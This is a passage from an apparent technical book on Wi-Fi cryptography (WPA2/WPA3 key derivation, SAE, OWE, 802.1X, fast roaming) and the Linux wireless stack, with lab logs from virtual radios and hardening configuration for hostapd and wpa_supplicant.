## 9.9 The key hierarchy and KDFs

Figure 9.1 is the whole hierarchy; this section is the arithmetic.

### 9.9.1 From credential to PMK

- **WPA2-Personal:** `PMK = PBKDF2(HMAC-SHA1, passphrase, SSID, 4096, 256)` — 4096
  iterations, SSID as salt, 256-bit output (IEEE 802.11 / RFC 2898). The SSID
  salt is why the same passphrase on two SSIDs gives different PMKs, and why
  precomputed "PMK tables" are SSID-specific.
- **WPA3-Personal:** the PMK is the **output of SAE** (§9.10) — 256 or 384 bits
  depending on the group's hash. There is no PBKDF2 and no passphrase-derived
  value on the air.
- **Enterprise (802.1X):** the EAP method exports a **Master Session Key (MSK)**;
  the first 256 bits become the PMK (§9.12).
- **OWE:** the PMK is derived from the ECDH shared secret by HKDF (§9.11).

**PMKID** (used in message 1 and for PMKSA caching/roaming) is a 128-bit tag over
the PMK and the two MAC addresses — `HMAC-SHA1-128(PMK,"PMK Name"|AA|SPA)` for
WPA2, `HMAC-SHA256` for the SHA-256/SAE AKMs. Wire format in §8.6; the PMKID leak
is §18.10.5.

### 9.9.2 From PMK to PTK, and the split

The PTK length depends on the AKM/cipher. For CCMP-128 the PTK is **384 bits**:

| Part | WPA2-CCMP size | Role |
|---|---|---|
| **KCK** (Key Confirmation Key) | 128-bit | EAPOL-Key MIC |
| **KEK** (Key Encryption Key) | 128-bit | encrypts GTK/IGTK KDEs (msg 3) |
| **TK** (Temporal Key) | 128-bit | CCMP/GCMP data cipher |

For GCMP-256 / Suite-B-192 the PRF is HMAC-SHA384 and the split widens (KCK 192,
KEK 256, TK 256). The **EAPOL-Key MIC algorithm** is chosen by AKM: HMAC-SHA1-128
(legacy PSK/802.1X), **AES-CMAC-128** (SHA-256 AKMs and SAE), HMAC-SHA256/384
(SHA-256/384 AKMs). The MIC field is 16 octets for the 128-bit variants and 24 for
SHA-384 — the lab shows `mic_len=16` for both WPA2-PSK and SAE.

### 9.9.3 Group keys and the group handshake

The **GTK** (group/broadcast data), **IGTK** (protected group management) and
**BIGTK** (beacon protection) are generated by the authenticator, wrapped with the
KEK, and delivered as **KDEs** in 4-way message 3 (and refreshed by the two-message
**group key handshake**). Anti-replay is per-key: the 48-bit PN for data/GTK, the
6-octet IPN for BIP/IGTK, plus the EAPOL-Key **replay counter** on the handshake
itself. The group-key design is also the root of the insider "Hole196" issue
(§18.10.2) — a GTK is shared by all members, so it authenticates the sender's
*membership*, not the sender.

### 9.9.4 KDF illustration (lab)

The script below re-implements PBKDF2, the 802.11 PRF and an ECDH exchange on
**fixed lab-only inputs** so the shapes are visible. These are illustrations, not
extracted keys; the real session keys never leave the kernel and `wpa_supplicant`
itself redacts them (§9.15).

<!-- include-code: python ../examples/crypto/kdf-demo.py -->

```text
## 1. PMK = PBKDF2-HMAC-SHA1(passphrase, SSID, 4096, 32)  [WPA2-PSK]
   PMK (256b)  = 3fa47f1eabbf0f0823d862b99ba876176f23302324302ed7b6dfcd16c0949964
## 2. PTK = PRF-384(PMK, 'Pairwise key expansion', MACs|Nonces)
   KCK (128b)  = 3a2eca3811829578d7782447138ee549   (EAPOL-Key MIC key)
   KEK (128b)  = f8632043bf3f70fbbc930c39f90840d5   (EAPOL-Key encryption key)
   TK  (128b)  = 20c4b2dc54d99a2ebe05dc0ccdf1b5c9   (CCMP data key)
## 3. ECDH over NIST P-256 (SAE/OWE group 19): shared secret match
   shared secret (A side) = eebc518e0f0efd17a016d1ab5bdd14e1ddfb2c4316690009...
   shared secret (B side) = eebc518e0f0efd17a016d1ab5bdd14e1ddfb2c4316690009...
   match = True   (this z seeds the PMK in OWE and SAE)
```

## 9.10 SAE / Dragonfly (WPA3-Personal)

SAE is a **password-authenticated key exchange** (RFC 7664 "Dragonfly"; the
802.11 profile adds the Wi-Fi specifics). Both peers, knowing the password,
derive the same secret **Password Element (PWE)** on an agreed group, then run a
balanced commit/confirm exchange that proves knowledge of the password and yields
a fresh high-entropy PMK — without ever transmitting anything a passive observer
or active impersonator can test offline.

### 9.10.1 Groups

SAE runs over a finite cyclic group identified by a registry number (the IANA IKE
"Group Description" registry; the group travels in the SAE Commit, §8.6.6):

| Group | Type | Note |
|---|---|---|
| 19 | 256-bit ECP (NIST P-256) | the common default |
| 20 | 384-bit ECP (NIST P-384) | Suite-B / high security |
| 21 | 521-bit ECP (NIST P-521) | |
| 22–24 | MODP (1024/2048/2048-bit) | legacy FFC; avoid |
| 27–30 | Brainpool ECP (224–512-bit) | optional |

ECC groups (19–21) are preferred; the NIST curve ↔ number mapping is RFC 5903
(groups 19/20/21 = 256/384/521-bit random ECP). *[Verified against the IANA
registry and RFC 7664; the exact set an 802.11 build offers is a policy of that
build.]*

### 9.10.2 PWE: hunting-and-pecking vs Hash-to-Element

- **Hunting-and-pecking** (original RFC 7664): iterate a counter, hash
  `H(max(A,B)|min(A,B)|password|counter)` to a candidate, and test whether it
  lands on the curve; a fixed minimum number of iterations (`k`, ≥ 40
  recommended) is always run to blunt timing leaks. The residual timing/cache
  side channel is exactly what **Dragonblood** (§18.10.6) exploited.
- **Hash-to-Element (H2E)**: a constant-time, single-shot derivation of the PWE
  (a hash-to-curve construction) that removes the iteration side channel. H2E is
  signalled by the **RSNXE** bit (§8.5.8) and SAE status 126, and is the modern
  default. In 2026, require H2E (`sae_pwe=1`, or `2` for transition). *[H2E's
  RSNXE bit and construction are defined in IEEE 802.11, not in RFC 7664/9380.]*

The lab log below shows a station deriving the PT for groups 19/20/21 and then
`Derive PWE from PT` — the H2E path.

### 9.10.3 Commit, confirm, and the PMK

```text
Commit  (auth seq 1):  scalar, Element      (+ optional anti-clogging token)
Confirm (auth seq 2):  confirm = H(kck | scalar | peer-scalar
                                   | Element | peer-Element | <send-confirm>)
```

Each peer picks a random `private` and `mask`, sends `scalar = (private+mask) mod
q` and `Element = inverse(mask·PWE)`; combining its own secret with the peer's
scalar/Element yields a **shared secret `ss`**, from which `KDF(ss, "...")`
produces the KCK (for the confirm hash) and the **PMK**. A wrong password makes
the confirm check fail — one online guess per exchange, never an offline test.
An **anti-clogging token** (a stateless cookie the AP demands under load) resists
commit floods. *[The anti-clogging token and the exact 802.11 KDF are in IEEE
802.11; RFC 7664 defines only the abstract exchange and cites SP 800-108 for the
KDF.]*

- **Forward secrecy:** the per-exchange randomness means a later password
  compromise does not decrypt past captures.
- **SAE-PK:** an anti-evil-twin extension that anchors the AP to a public key, so
  a rogue AP that learns the password still cannot impersonate the real one.
- **Transition mode:** WPA2/WPA3-mixed lets PSK and SAE coexist on one BSS — safe
  only as a migration step (§18.10.7).

Linux: SAE is **entirely user space** — hostapd/`wpa_supplicant`
`src/common/sae.c`, with ECDH/field arithmetic from the chosen crypto backend
(OpenSSL, wolfSSL, or the internal library). Only the resulting PMK/keys cross
into the kernel (§9.14). Dragonblood and its fixes: §18.10.6.

```text
# wpa_supplicant -dd, SAE-H2E to a WPA3 AP (lab; no key bytes shown)
Derive PT - group 19
Derive PT - group 20
Derive PT - group 21
Derive PWE from PT
SME SAE commit
Peer commit-scalar  - hexdump(len=32): 58 b9 17 f9 1b 18 a4 94 ...
Peer commit-element(x) - hexdump(len=32): b6 36 01 cb 5b 4c 26 da ...
SME SAE confirm
peer-send-confirm 1
```

## 9.11 OWE / Enhanced Open

**OWE** (RFC 8110, Wi-Fi Alliance "Enhanced Open") gives *unauthenticated but
encrypted* access to open networks: no password, but every station gets a unique
PMK from a **Diffie-Hellman** exchange, so passive eavesdropping and the old
"everyone shares the open-network keystream" problem both disappear.

- During association the station and AP exchange a **Diffie-Hellman Parameter
  element** (Element ID 255, Extension 32) carrying the group and the public key;
  the group MUST include **19** (256-bit ECP), with 20/21 optional.
- Both compute the ECDH shared secret `z` and derive the PMK (RFC 8110 §4.4):

```text
prk  = HKDF-extract(C | A | group, z)        # C,A = client,AP public keys
PMK  = HKDF-expand(prk, "OWE Key Generation", n)
PMKID = Truncate-128( Hash(C | A) )
```

The hash follows the curve size (SHA-256 for ≤256-bit, SHA-384, SHA-512). The PMK
then drives the normal 4-way handshake, so OWE data protection is ordinary
CCMP/GCMP with **PMF required**. *[PMK/PMKID derivation verified against RFC 8110;
groups 20/21 are standard practice, not named by RFC 8110.]*

OWE provides **no authentication** — an active rogue AP can still interpose
(detect it by beacon/behavioural monitoring, §18). **OWE transition mode** pairs a
hidden OWE BSS with a visible open BSS for legacy clients (§18.10.7). Linux: OWE
is user space (`wpa_supplicant`/hostapd + crypto backend, with a kernel
`NL80211_CMD_*` offload option on some drivers); the lab shows a station
negotiating AKM `00-0F-AC:18` with `pmf=2` (§9.15).

## 9.12 802.1X / EAP cryptography

In Enterprise, EAP runs *inside* 802.1X (EAPOL) between supplicant and
authenticator, and over **RADIUS** between authenticator and server; the method
exports an **MSK** whose first 256 bits become the PMK, after which the 4-way
handshake is identical to Personal. Overview here; attacks in §18.6/§18.10.9.

- **EAP-TLS** — mutual X.509 certificates inside a TLS tunnel; the MSK is exported
  from the TLS key schedule (TLS 1.2 PRF or TLS 1.3 exporter). Strongest; no
  password to phish.
- **PEAP / EAP-TTLS** — a server-authenticated TLS tunnel protecting an inner
  credential (often MSCHAPv2); only as strong as server-cert validation on the
  client.
- **EAP-PWD** — password-authenticated using the same Dragonfly primitive as SAE
  (shared CVE history, §18.10.9).
- **EAP-FAST, EAP-SIM/AKA** — PAC-based and SIM-based variants.

**TLS versions:** require TLS 1.2+ (1.3 where the stack supports it) and client
validation of the server certificate — unvalidated PEAP/TTLS is the classic
enterprise-evil-twin hole.

**Suite-B-192 (WPA3-Enterprise 192-bit / CNSA):** data **GCMP-256**, management
**BIP-GMAC-256**, KDF/PRF **HMAC-SHA-384**, AKM **`00-0F-AC:12`**
(`WLAN_AKM_SUITE_8021X_SUITE_B_192`), key exchange **ECDHE** and signatures
**ECDSA** over **NIST P-384**, TLS 1.2+ with a P-384 (or RSA-3072) server
certificate. *[AES-256-GCM + SHA-384 confirmed from public WPA3 documentation; the
GCMP-256/BIP-GMAC-256/P-384 specifics are the IEEE 802.11 Suite-B profile; the AKM
selector is verified from `ieee80211.h`.]*

**RADIUS key transport.** The MSK is carried from server to authenticator in the
RADIUS `MS-MPPE-Send/Recv-Key` attributes, encrypted with the shared RADIUS
secret. Classic RADIUS/UDP authenticates responses weakly, which is the
**BlastRADIUS** forgery (CVE-2024-3596); mitigate with Message-Authenticator
enforcement or RadSec (TLS) — §18.10.9.

## 9.13 Fast BSS Transition (802.11r) key hierarchy

802.11r speeds roaming by pre-distributing keys so the full 4-way handshake need
not rerun at every AP. The PMK becomes a **two-level hierarchy**:

- **PMK-R0** — derived once from the MSK/PSK at the **R0 Key Holder** (typically a
  controller), named by a PMKR0Name.
- **PMK-R1** — derived per target AP (**R1 Key Holder**) from PMK-R0, named by a
  PMKR1Name and pushed to candidate APs.
- The **FT 4-way handshake** (or the FT Authentication exchange) then derives the
  PTK from PMK-R1 at roam time, cutting latency.

The MDE/FTE information elements that carry the names are in §8.5.9; the FT AKMs
are `00-0F-AC:3/4/9/13` (FT-802.1X, FT-PSK, FT-SAE, FT-802.1X-SHA384). FT was also
part of the KRACK key-reinstallation surface (§18.10.4).

## 9.14 The Linux implementation: where the crypto runs

![Figure 9.4: where Wi-Fi cryptography runs on Linux](diagrams/ch09-crypto-impl.svg)

The single most important fact: **the authentication/key-agreement crypto lives in
user space; the per-frame data crypto lives in the kernel (or the NIC).**

- **User space (hostapd / `wpa_supplicant` / iwd).** SAE, OWE and the EAP/TLS
  stack, plus the 4-way-handshake PRF and EAPOL-Key MIC, all run here, using a
  crypto backend (OpenSSL, wolfSSL, or the internal library). `src/common/sae.c`
  does SAE; `src/rsn_supp/wpa.c` / `src/ap/wpa_auth.c` run the handshake. The
  derived **PTK/GTK/IGTK/BIGTK** are then pushed to the kernel.
- **The nl80211 boundary.** Keys cross via `NL80211_CMD_NEW_KEY` (cfg80211 →
  mac80211 `set_key`). The kernel never sees the passphrase, the PMK, or the SAE
  exchange — only the installed temporal keys and the data frames.
- **Kernel data path — software crypto.** When the driver cannot (or is told not
  to) offload a cipher, mac80211 does it in software:
  `net/mac80211/wep.c`, `tkip.c` + `michael.c`, `aes_ccm.c`, `aes_gcm.c`,
  `aes_cmac.c`, `aes_gmac.c`, `wpa.c` (`key.c` owns `struct ieee80211_key`).
  These call the **kernel crypto API** / `lib/crypto`: `ccm(aes)`, `gcm(aes)`,
  `cmac(aes)`, `aes`, and `libarc4`. The lab kernel selects exactly these.
- **Kernel/driver — hardware offload.** Where the NIC supports it, `set_key`
  programs the key into hardware and the division of labour is encoded in
  `enum ieee80211_key_flags` (`GENERATE_IV`, `GENERATE_MMIC`, `PAIRWISE`,
  `SW_MGMT_TX`, …) — detailed in §10.6.6. mac80211 falls back to software per
  cipher if the driver declines. On `mac80211_hwsim` there is **no offload**, so
  every cipher runs in software through the crypto API — convenient for
  observing it (§9.15).
- **FIPS/regulatory.** The same kernel crypto API backs a FIPS-140 module when the
  kernel is built and booted in FIPS mode; the Wi-Fi ciphers (AES-CCM/GCM, CMAC)
  are standard NIST algorithms, so a FIPS deployment uses the approved GCMP-256 /
  BIP-GMAC-256 / SHA-384 Suite-B profile (§9.12). (rfkill, being radio on/off, is
  unrelated to crypto.)

## 9.15 Seeing the negotiated crypto (lab)

All of the following is on `mac80211_hwsim` virtual radios in the lab VM — no real
RF, a lab-only passphrase (`labpass123`), and **no real session key is ever
printed** (`wpa_supplicant` logs show `[REMOVED]` in place of key bytes, and
debugfs exposes the cipher and key index but never the bytes). Helpers:
`examples/crypto/crypto-negotiated.sh`, `crypto-handshake.sh`, `crypto-modules.sh`,
driven by `examples/crypto/run.sh` → `results/crypto-*.txt`.

### 9.15.1 The negotiated AKM and ciphers

Four APs (WPA2-CCMP, WPA3-SAE-H2E, OWE, PMF-required WPA2-PSK-SHA256) with a
station on each, reading the suite from both sides:

```text
# WPA3-SAE station view          # WPA3-SAE AP view
#   (wpa_cli status)             #   (hostapd_cli get_config / all_sta)
key_mgmt=SAE                     key_mgmt=SAE
pairwise_cipher=CCMP             rsn_pairwise_cipher=CCMP
group_cipher=CCMP                group_cipher=CCMP
mgmt_group_cipher=BIP            AKMSuiteSelector=00-0f-ac-8
pmf=2                            SelectedPairwiseCipher=00-0f-ac-4
wpa_state=COMPLETED
```

AKM selectors observed: WPA2-PSK `00-0f-ac-2`, WPA2-PSK-SHA256 `00-0f-ac-6`,
SAE `00-0f-ac-8`, OWE `00-0f-ac-18`; pairwise CCMP `00-0f-ac-4`; group management
`BIP` whenever PMF is on. `iw dev wlan0 link` shows the association from the
station; a capture decode of the RSNE/RSNXE is cross-referenced in §8.5.6 and
the real captures of §8.9.

### 9.15.2 The handshakes' crypto in the logs

`wpa_supplicant -dd` for the WPA2 4-way (see §9.5 for the SAE excerpt):

```text
WPA: RX message 1 of 4-Way Handshake from 02:00:00:00:00:00 (ver=2)
PTK derivation using PRF(SHA1)
PTK - hexdump(len=48): [REMOVED]
WPA: Sending EAPOL-Key 2/4   ... ver=2 mic_len=16 key_mgmt=0x2
WPA: RX message 3 of 4-Way Handshake
GTK in EAPOL-Key - hexdump(len=24): [REMOVED]
WPA: Installing PTK to the driver
WPA: Installing GTK to the driver (keyidx=1 tx=0 len=16)
WPA: Key negotiation completed with 02:00:00:00:00:00 [PTK=CCMP GTK=CCMP]
```

### 9.15.3 The kernel crypto behind it

`/proc/crypto` and debugfs confirm the software path and the installed keys
(cipher + index only):

```text
# /proc/crypto transforms mac80211 requests (hwsim = all software)
ccm(aes)  -> ccm_base(ctr-aes-lib,cbcmac-aes-lib)
gcm(aes)  -> gcm-aes-lib
cmac(aes) -> cmac-aes-lib
aes       -> aes-lib
# lsmod: libarc4 ... 1 mac80211   (RC4 for WEP/TKIP, via lib/crypto)

# debugfs: installed keys show the cipher suite and index, never the bytes
/sys/kernel/debug/ieee80211/phy0/keys/1  algorithm=00-0f-ac:4 keyidx=1
/sys/kernel/debug/ieee80211/phy0/keys/2  algorithm=00-0f-ac:4 keyidx=0
```

`algorithm=00-0f-ac:4` is CCMP; keyidx 0 is the pairwise key, keyidx 1 the GTK.

## 9.16 Hardening: what to require in 2026

> **Require in 2026**
>
> - **WPA3-SAE only, Hash-to-Element** (`key_mgmt=SAE`, `sae_pwe=1`; `2` only
>   during a transition). Drop WPA2 mixed mode once clients allow.
> - **PMF required** everywhere (`ieee80211w=2`); mandatory at 6 GHz anyway.
> - **Disable TKIP, WEP and WPS.** Pairwise/group **CCMP** minimum; prefer
>   **GCMP-256** on capable hardware.
> - **Enterprise:** Suite-B-192 — `key_mgmt=WPA-EAP-SUITE-B-192`,
>   `rsn_pairwise=GCMP-256`, `group_mgmt_cipher=BIP-GMAC-256`, EAP-TLS with P-384
>   certs; enforce server-cert validation on clients.
> - **RADIUS:** require Message-Authenticator / move to RadSec (BlastRADIUS,
>   §18.10.9).
> - Long, high-entropy SAE passwords; enable **beacon protection** and
>   **SAE-PK**/**OWE** where supported.

The exact `hostapd` / `wpa_supplicant` knobs:

```text
# hostapd — WPA3-Personal, H2E, PMF required, CCMP (GCMP-256 where supported)
wpa=2
wpa_key_mgmt=SAE
rsn_pairwise=CCMP            # or GCMP-256
group_mgmt_cipher=AES-128-CMAC   # BIP-CMAC-128; or BIP-GMAC-256 for Suite-B
ieee80211w=2                 # PMF required
sae_pwe=1                    # Hash-to-Element only
sae_require_mfp=1
# WPA3-Enterprise 192-bit:
# wpa_key_mgmt=WPA-EAP-SUITE-B-192
# rsn_pairwise=GCMP-256
# group_mgmt_cipher=BIP-GMAC-256

# wpa_supplicant (station) network block
key_mgmt=SAE
ieee80211w=2
sae_pwe=1                    # global option in wpa_supplicant
# and globally, to refuse downgrades:
#   pmf=2
```

Cross-reference the config/sysctl chapter for the surrounding operational policy
(regulatory domain, rfkill, NetworkManager/iwd defaults) and §18 for the attack
rationale behind each control.


# 10. The Linux Wireless Stack

Linux does not have *a* Wi-Fi driver; it has a *stack*. A frame on its way from
an application to the air passes through the socket layer, a soft-MAC engine, a
configuration-and-regulatory core, a driver, and firmware, and a control plane
of netlink messages and user-space daemons steers all of it. This chapter
describes that stack — **cfg80211**, **mac80211** and **nl80211** in the kernel
— and every Linux component bolted to it, from `wpa_supplicant` down to the
`regulatory.db` blob on disk. Drivers themselves are the subject of Chapter 11
and the day-to-day configuration of the user-space daemons is Chapter 13; here
the focus is the *architecture*: what each layer is, where a responsibility
lives, and how the pieces talk. Everything below was checked against the Linux
7.3 source (`net/wireless`, `net/mac80211`, `include/net/cfg80211.h`,
`include/net/mac80211.h`, `include/uapi/linux/nl80211.h`) and exercised in the
`mac80211_hwsim` lab (§10.13, Chapter 20); the probe scripts are in
`examples/stack/` and their output in `results/stack-*.txt`.

![Figure 10.1: the Linux Wi-Fi stack from applications to the radio](diagrams/ch10-linux-stack.svg)

## 10.1 The layered architecture

Read the stack top to bottom. Each layer has one job and a narrow interface to
the layer below it.

| Layer | What it is | Source |
|---|---|---|
| **Applications** | NetworkManager, systemd-networkd, `iw`, your own tools | — |
| **Supplicant / AP daemon** | `wpa_supplicant` or `iwd` (station), `hostapd` (AP): authentication, SAE/EAP, the 4-way handshake, roaming logic | user space |
| **nl80211** | the kernel⇄user-space API over *generic netlink*: commands (scan, connect, set key, start AP) and asynchronous events (scan done, connected, deauth) | `net/wireless/nl80211.c`, `uapi/linux/nl80211.h` |
| **cfg80211** | the configuration and **regulatory** core; the one API every driver registers with (a `wiphy`); holds the BSS/scan cache and the FullMAC connection state machine | `net/wireless/*.c` |
| **mac80211** | the soft-MAC: management-frame generation, rate control, aggregation, power save, crypto glue — used only by SoftMAC drivers | `net/mac80211/*.c` |
| **Driver** | SoftMAC (`ath9k`, `iwlwifi`, `mt76`…) on mac80211, or FullMAC (`brcmfmac`, `mwifiex`) directly on cfg80211 | `drivers/net/wireless/` |
| **Firmware** | loaded into the chip at probe via `request_firmware()` from `/lib/firmware` | `linux-firmware` |

Two orthogonal flows run through these layers. The **control path** carries
configuration and events: a daemon issues an nl80211 command, cfg80211 validates
it against the `wiphy`'s capabilities and the regulatory domain, then calls into
either mac80211 (SoftMAC) or the driver (FullMAC); events flow back up as
netlink multicast messages. The **data path** carries actual packets: it never
touches nl80211 at all — it runs through the netdev, mac80211's TX/RX handlers
and the driver (§10.3). Keeping the two apart is the single most useful mental
model for the whole stack: `iw`, `wpa_supplicant` and `iwd` are *control-plane*
programs; your `ping` is *data-plane* traffic the kernel moves on its own.

### 10.1.1 Where a responsibility lives

The recurring question when reading the stack is "who does this?" The answer
depends on the SoftMAC/FullMAC split (§10.2) and on whether the function is
MLME, data, or policy:

- **Building and parsing 802.11 management frames** — mac80211 for SoftMAC
  managed/AP/mesh modes; the chip firmware for FullMAC.
- **The authentication/association state machine (MLME)** — mac80211 for
  SoftMAC *managed* mode; cfg80211's SME for FullMAC; **user space** for SAE,
  OWE and FILS, which run in `wpa_supplicant`/`iwd`/`hostapd` and are injected
  through nl80211 (`EXTERNAL_AUTH`, `CONTROL_PORT_FRAME`). See §10.9 and
  Figure 10.4.
- **Rate control, aggregation, power save, fragmentation, crypto offload** —
  mac80211 (SoftMAC) or firmware (FullMAC).
- **Regulatory enforcement, the BSS cache, interface lifecycle, rfkill** —
  cfg80211, for every driver regardless of type.

## 10.2 SoftMAC vs FullMAC: the driver split

The deepest architectural fork in the stack is *where the 802.11 MAC runs*.

**SoftMAC** — the host runs the MAC in `mac80211`. The driver registers an
`ieee80211_hw` and a set of `ieee80211_ops`; mac80211 builds management frames,
runs rate control and aggregation, assigns sequence numbers, and hands
ready-to-send frames to the driver's `.tx()` callback. Most Atheros
(`ath9k`/`ath1xk`), Intel (`iwlwifi`), MediaTek (`mt76`) and Realtek
(`rtw88`/`rtw89`) PCIe/USB parts are SoftMAC. More host visibility and control;
monitor mode and injection work well.

**FullMAC** — the chip firmware runs the MAC. The driver sits *directly* on
cfg80211 (it registers a `wiphy` and implements `cfg80211_ops`, but uses no
mac80211) and exchanges high-level commands ("connect to this BSS", "here is the
PSK"). Most Broadcom (`brcmfmac`), Marvell/NXP (`mwifiex`) and many SDIO/embedded
chips are FullMAC. Lower host load and power; monitor mode and injection are
often limited or absent, and the stack sees less of what happens on the air.

The two share cfg80211, nl80211 and user space. The difference is visible from
the netlink side: a SoftMAC managed connection uses the fine-grained
`NL80211_CMD_AUTHENTICATE` / `ASSOCIATE` pair (the supplicant drives each MLME
step), whereas a FullMAC device uses the single coarse `NL80211_CMD_CONNECT`
and lets cfg80211's SME or the firmware do the rest (§10.5.4, §10.8).

## 10.3 The data path: TX, RX and the 802.11↔802.3 conversion

![Figure 10.2: the mac80211 TX/RX data path and the 802.11↔802.3 conversion](diagrams/ch10-datapath.svg)

A wireless netdev (`wlan0`) presents an ordinary Ethernet interface to the IP
stack: it carries 802.3 frames with 6-byte source/destination MACs. On the air,
802.11 uses a longer header (up to four addresses, a sequence-control field, QoS
and HT control, and the LLC/SNAP shim). mac80211 performs the translation; this
is one of its core jobs and it is where SoftMAC and FullMAC differ most in
visibility.

**Transmit.** `ieee80211_subif_start_xmit()` takes the 802.3 skb from the netdev
and `ieee80211_build_hdr()` rewrites it into an 802.11 data frame: it selects the
addressing (ToDS/FromDS depending on managed/AP/mesh), inserts the QoS control
for the chosen Access Category (§5.3), optionally forms an **A-MSDU**, assigns
the sequence number, and enqueues the frame on a **TXQ**. The intermediate
software queues are managed by FQ-CoDel with **airtime fairness** and **AQL**
(airtime queue limits) so one slow station cannot monopolise the medium
(`net/mac80211/tx.c`, `airtime.c`). Rate control (**minstrel_ht**,
`rc80211_minstrel_ht.c`) picks the MCS, `wpa.c` applies encryption (or marks the
frame for hardware crypto), fragmentation and A-MPDU aggregation happen as
configured, and the frame is handed to the driver's `.tx()` op as a PPDU.

**Receive.** The driver calls `ieee80211_rx()` (or `ieee80211_rx_irqsafe()`).
mac80211 runs the frame through an ordered chain of RX handlers
(`net/mac80211/rx.c`): decryption, defragmentation, duplicate and sequence
checks, the Block-Ack **reorder buffer** (`agg-rx.c`), and finally
de-encapsulation back to 802.3 with `ieee80211_data_to_8023()` (and
`ieee80211_amsdu_to_8023s()` to split an aggregate), before `netif_receive_skb()`
delivers it to the IP stack. These helpers are exported from
`include/net/cfg80211.h`, so FullMAC drivers that deliver already-de-aggregated
802.3 frames reuse the same conversion code.

On FullMAC the firmware does the header translation and hands the driver 802.3
frames directly, which is why a FullMAC card in monitor mode (if supported at
all) often cannot show the real 802.11 headers.

## 10.4 Interface types (the virtual-interface model)

A single radio is a **wiphy**; on top of it the stack creates one or more
**virtual interfaces** (vifs), each with a type. The kernel enumerates the types
in `enum nl80211_iftype`; which combinations a given radio can run at once is
advertised as *interface-combinations* in `iw list`. The v7.3 types are:

| `NL80211_IFTYPE_…` | Name | Role |
|---|---|---|
| `STATION` | managed | an ordinary client joining an AP's BSS |
| `AP` / `AP_VLAN` | access point | runs a BSS (with `hostapd`); VLAN sub-interfaces |
| `ADHOC` | IBSS | peer-to-peer ad-hoc cell, no AP |
| `MONITOR` | monitor | raw 802.11 capture/injection with radiotap (Chapter 17) |
| `MESH_POINT` | mesh | 802.11s mesh node (§10.9.2) |
| `WDS` | 4-addr bridge | legacy point-to-point wireless distribution |
| `P2P_CLIENT` / `P2P_GO` / `P2P_DEVICE` | Wi-Fi Direct | the P2P roles (§10.9.1) |
| `OCB` | 802.11p/OCB | outside-the-context-of-a-BSS (V2X) |
| `NAN` / `NAN_DATA` | NAN | Neighbor Awareness Networking discovery + data path |
| `PD` | pairing device | the newer device-pairing interface type |

You create and destroy vifs with `iw phy phyN interface add … type …` (which
issues `NL80211_CMD_NEW_INTERFACE`); a managed `wlanN` is created automatically
when the driver registers. A monitor vif can coexist with a managed one if the
radio's interface-combinations allow it — the usual way to sniff without
dropping your connection (Chapter 17).

## 10.5 cfg80211: the configuration and regulatory core

`cfg80211` is the kernel's wireless configuration layer and the **only** API a
driver registers with. It owns the device model, the regulatory subsystem, the
scan/BSS cache, the FullMAC connection state machine, rfkill integration and the
legacy WEXT shim. It exposes nothing to user space directly — nl80211 (§10.8) is
its front end — and it offers drivers a large operations table.

### 10.5.1 wiphy registration and cfg80211_ops

A driver allocates a `struct wiphy` with `wiphy_new()` / `wiphy_new_nm()`, fills
in its bands, channels, supported interface types, cipher suites, features and
limits, then calls `wiphy_register()`. The `wiphy` is the radio; each resulting
network interface is a `struct wireless_dev` (`wdev`). From that point the device
appears under `/sys/class/ieee80211/phyN` (§10.11) and is addressable over
nl80211.

Behaviour is driven through `struct cfg80211_ops` — in v7.3 roughly **130**
callbacks. A SoftMAC driver never fills this in itself; mac80211 provides a
generic implementation (`net/mac80211/cfg.c`) and the driver only sees the
`ieee80211_ops` below it. A FullMAC driver implements `cfg80211_ops` directly.
Representative members:

| Group | Callbacks (`cfg80211_ops.*`) |
|---|---|
| Interfaces | `add_virtual_intf`, `change_virtual_intf`, `del_virtual_intf`, `add_intf_link` |
| Scan / connect | `scan`, `sched_scan_start`, `connect`, `disconnect`, `auth`, `assoc`, `deauth`, `disassoc`, `join_ibss` |
| Keys / security | `add_key`, `get_key`, `del_key`, `set_pmksa`, `set_rekey_data`, `external_auth`, `update_owe_info` |
| AP | `start_ap`, `stop_ap`, `change_bss`, `add_station`, `change_station`, `get_station`, `dump_station` |
| Mesh / OCB | `join_mesh`, `join_ocb` |
| Radio / power | `set_tx_power`, `set_antenna`, `set_power_mgmt`, `set_monitor_channel`, `set_wakeup` |
| Off-channel / mgmt | `remain_on_channel`, `mgmt_tx` |
| Measurement | `start_pmsr`, `get_ftm_responder_stats` |
| TDLS | `tdls_oper` |

### 10.5.2 The BSS cache and scanning

cfg80211 keeps a cache of seen BSSes (`net/wireless/scan.c`). A scan request
(`NL80211_CMD_TRIGGER_SCAN`) is validated and passed to the driver's `scan` op;
beacons and probe responses are fed back with `cfg80211_inform_bss()`, the cache
is aged, and when the scan finishes cfg80211 emits `NL80211_CMD_NEW_SCAN_RESULTS`
on the *scan* multicast group. User space then retrieves the table with a
`NL80211_CMD_GET_SCAN` dump — this is exactly what `iw dev … scan` and the
`examples/` scan programs do. **Scheduled scan** (`START_SCHED_SCAN`) lets the
driver/firmware scan on a timer and wake the host only on a match, which is how
laptops find a known network while suspended.

### 10.5.3 The regulatory subsystem

Radio regulation — which frequencies, at what power, with DFS or not — is
enforced in cfg80211, not in the driver or user space. Its inputs are combined
by the regulatory core (`net/wireless/reg.c`):

- **The in-kernel regulatory database.** Since Linux 4.15 the rules live in a
  signed blob, `/lib/firmware/regulatory.db` (package `wireless-regdb`), loaded
  with `request_firmware()`; the old user-space **CRDA** daemon is obsolete.
  With `CONFIG_CFG80211_REQUIRE_SIGNED_REGDB` the blob's signature
  (`regulatory.db.p7s`) is verified, so it cannot be swapped for a permissive one
  (§12).
- **User hint.** `iw reg set <CC>` issues `NL80211_CMD_REQ_SET_REG`; cfg80211
  looks up the country and applies its rules.
- **Country IEs.** A beacon can carry the AP's country; cfg80211 can follow it
  ("**world roaming**"), tightening to the local rules on association.
- **Beacon hints.** Seeing activity on a channel can relax passive-scan/no-IR
  flags where the database allows.
- **Driver callback.** A driver may set a `reg_notifier` to be told of changes
  and re-program its hardware; self-managed devices
  (`REGULATORY_WIPHY_SELF_MANAGED`, e.g. `iwlwifi` with firmware regulatory)
  manage their own domain and only inform cfg80211.

The special "**world**" domain (`00`) is the conservative default before a
country is known: passive scanning on most channels, no 6 GHz AP, no radar
channels. **DFS** (Dynamic Frequency Selection) is handled here too:
`NL80211_CMD_RADAR_DETECT` starts the channel-availability check, and a radar
hit triggers a channel switch away from the affected 5 GHz band. The `reg`
multicast group carries `REG_CHANGE` / `WIPHY_REG_CHANGE` events;
`NL80211_CMD_RELOAD_REGDB` re-reads the database after a package update.

